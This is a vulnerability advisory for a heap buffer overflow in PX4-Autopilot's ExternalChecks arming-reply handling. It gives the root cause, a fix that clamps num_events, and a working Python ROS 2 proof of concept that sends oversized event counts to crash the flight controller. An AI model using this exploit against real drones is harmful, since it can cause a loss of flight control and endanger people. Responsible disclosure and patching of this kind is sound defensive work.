# Heap Buffer Overflow in PX4-Autopilot `ExternalChecks`

A heap-based buffer overflow vulnerability exists in PX4-Autopilot in `src/modules/commander/HealthAndArmingChecks/checks/externalChecks.cpp`.

The `ExternalChecks` module processes externally supplied `arming_check_reply` messages and uses the `num_events` field as the loop bound when iterating over the fixed-size `events` array. Because `num_events` is not validated against the array capacity, a crafted message with `num_events > 5` can cause out-of-bounds memory writes during event handling.

An attacker able to send a malicious DDS / ROS 2 message to this interface may trigger memory corruption and crash the PX4 process, resulting in denial of service. In flight scenarios, this could lead to loss of control or unsafe vehicle behavior.

**Affected component:**
`src/modules/commander/HealthAndArmingChecks/checks/externalChecks.cpp`

**Vulnerability type:**
CWE-122: Heap-based Buffer Overflow

**Impact:**
Remote denial of service through process crash; possible flight safety risk if triggered during operation.

**Root cause:**
Improper validation of the externally controlled `num_events` field before accessing a fixed-size array.


**PoC**
 ``` python
 #!/usr/bin/env python3
import rclpy
from rclpy.node import Node
from rclpy.qos import QoSProfile, ReliabilityPolicy, HistoryPolicy, DurabilityPolicy
from px4_msgs.msg import RegisterExtComponentRequest, RegisterExtComponentReply, ArmingCheckRequest, ArmingCheckReply, Event
import time

class ASanTriggerExploit(Node):
    def __init__(self):
        super().__init__('asan_trigger_exploit')

        qos = QoSProfile(
            reliability=ReliabilityPolicy.BEST_EFFORT,
            durability=DurabilityPolicy.VOLATILE,
            history=HistoryPolicy.KEEP_LAST,
            depth=1
        )

        self.reg_pub = self.create_publisher(RegisterExtComponentRequest, '/fmu/in/register_ext_component_request_v1', qos)
        self.reply_pub = self.create_publisher(ArmingCheckReply, '/fmu/in/arming_check_reply_v1', qos)
        self.reg_sub = self.create_subscription(RegisterExtComponentReply, '/fmu/out/register_ext_component_reply_v1', self.reg_cb, qos)
        self.req_sub = self.create_subscription(ArmingCheckRequest, '/fmu/out/arming_check_request_v1', self.req_cb, qos)

        self.my_reg_id = None
        self.is_registered = False
        self.get_logger().info("--- Step 1: Waiting for registration... ---")

    def send_registration(self):
        if self.is_registered: return
        msg = RegisterExtComponentRequest()
        msg.timestamp = int(time.time() * 1000000)
        msg.name = list(b'ASanNode'.ljust(25, b'\x00'))
        msg.px4_ros2_api_version = 1
        msg.register_arming_check = True
        self.reg_pub.publish(msg)

    def reg_cb(self, msg):
        if msg.success:
            self.my_reg_id = msg.arming_check_id
            self.is_registered = True
            self.get_logger().info(f"--- SUCCESS: Registered with ID {self.my_reg_id} ---")

    def req_cb(self, msg):
        if not self.is_registered: return

        reply = ArmingCheckReply()
        reply.timestamp = int(time.time() * 1000000)
        reply.request_id = msg.request_id
        reply.registration_id = self.my_reg_id
        
        reply.num_events = 10 
        
        reply.can_arm_and_run = True
        
        for i in range(5):
            e = Event()
            e.id = 0xDEADBEEF
            reply.events[i] = e

        self.reply_pub.publish(reply)
        self.get_logger().error(f"!!! ASan Poison Packet Sent: num_events=10 !!!")

def main():
    rclpy.init()
    node = ASanTriggerExploit()
    timer = node.create_timer(1.0, node.send_registration)
    rclpy.spin(node)
    rclpy.shutdown()

if __name__ == '__main__':
    main()
```


**Suggested fix:**
Validate or clamp `num_events` so it cannot exceed the size of the `events` array before entering the loop.

Example fix:

```cpp
const uint8_t safe_event_count = (reply.num_events > 5) ? 5 : reply.num_events;

for (int i = 0; i < safe_event_count; ++i) {
    memcpy(reply.events[i].arguments, &modes, sizeof(modes));
    reporter.addExternalEvent(reply.events[i], modes);
}
```

![230765704249212](vx_images/219297356594869.png)